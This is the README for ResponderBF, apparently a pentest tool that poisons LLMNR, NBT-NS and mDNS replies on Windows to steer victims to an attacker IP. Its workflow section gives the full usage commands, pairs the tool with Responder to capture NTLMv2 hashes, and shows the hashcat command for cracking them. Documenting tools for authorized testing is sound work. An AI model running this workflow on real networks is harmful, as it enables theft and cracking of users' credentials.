# ResponderBF — Responder's Best Friend

A C# LLMNR / NBT-NS / mDNS poisoner for Windows, designed as a companion tool to [Responder](https://github.com/lgandx/Responder) during internal network assessments in CTF and authorized penetration test environments. Redirects all local name resolution queries to a capture IP where Responder (or a similar listener) captures NTLMv2 hashes.

> **Legal Notice:** This tool is intended exclusively for use in legal contexts — CTF competitions, authorized penetration tests, and security lab environments (e.g. Hack The Box, TryHackMe, OSCP/CAPE labs). Do not use this tool against systems you do not own or have explicit written permission to test.

---

## What it does

Windows machines regularly broadcast name resolution queries over three protocols when DNS fails to resolve a hostname:

| Protocol | Port | Multicast |
|----------|------|-----------|
| LLMNR (Link-Local Multicast Name Resolution) | UDP 5355 | 224.0.0.252 |
| NBT-NS (NetBIOS Name Service) | UDP 137 | broadcast |
| mDNS (Multicast DNS) | UDP 5353 | 224.0.0.251 |

`ResponderBF` listens on all three simultaneously and responds to every query by claiming to be the target host — pointing the victim to your capture IP. When the victim then connects (e.g. to what it thinks is a file share), it sends Windows authentication credentials which Responder captures as NTLMv2 hashes.

---

## Usage

```
ResponderBF.exe -ip <capture_ip> -a [-v] [-o log.txt]
```

Must be run as **Administrator**.

| Flag | Description |
|------|-------------|
| `-ip <ip>` | **Required.** Your attacker/Kali IP — where Responder is listening |
| `-a` | Enable all protocols (recommended) |
| `-llmnr` | Enable LLMNR only (UDP 5355) |
| `-nbtns` | Enable NBT-NS only (UDP 137) |
| `-mdns` | Enable mDNS only (UDP 5353) |
| `-v` | Verbose — print every incoming query |
| `-o <file>` | Write log to file |

---

## Typical workflow

**Step 1 — Start Responder on your Kali machine:**
```bash
sudo responder -I eth0 -wrf
```

**Step 2 — Start ResponderBF on the Windows pivot host (as Administrator):**
```
ResponderBF.exe -ip 10.10.14.5 -a -v
```

**Step 3 — Wait.** When any machine on the subnet tries to resolve a non-existent hostname, ResponderBF poisons the response. The victim connects to your IP, Responder captures the NTLMv2 hash.

**Step 4 — Crack the hash:**
```bash
hashcat -m 5600 hashes.txt /usr/share/wordlists/rockyou.txt
```

---

## Example output

```
[12:34:01] [*] ResponderBF | Redirect IP: 10.10.14.5
[12:34:01] [+] LLMNR  UDP/5355 ready
[12:34:01] [+] NBT-NS UDP/137  ready
[12:34:01] [+] mDNS   UDP/5353 ready
[12:34:01] [*] Press Ctrl+C to stop
[12:34:22] [LLMNR] FILESERVER01 → 10.10.14.5  [192.168.1.45]
[12:34:22] [NBTNS] FILESERVER01 → 10.10.14.5  [192.168.1.45]
```

---

## Build from source

**.NET Framework (no install required on Windows):**
```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /out:ResponderBF.exe ResponderBF.cs
```

**.NET SDK:**
```
dotnet publish -c Release -r win-x64 --self-contained true /p:PublishSingleFile=true
```

---

## Notes

- Requires admin rights to bind to UDP ports 137, 5353, 5355.
- Works on the same subnet as the victims — poisoning is link-local only.
- If you want a standalone tool without needing Responder on Kali, use [x4n-spoof](https://github.com/x4n-pentest/x4n-spoof) which has a built-in HTTP NTLM capture server.
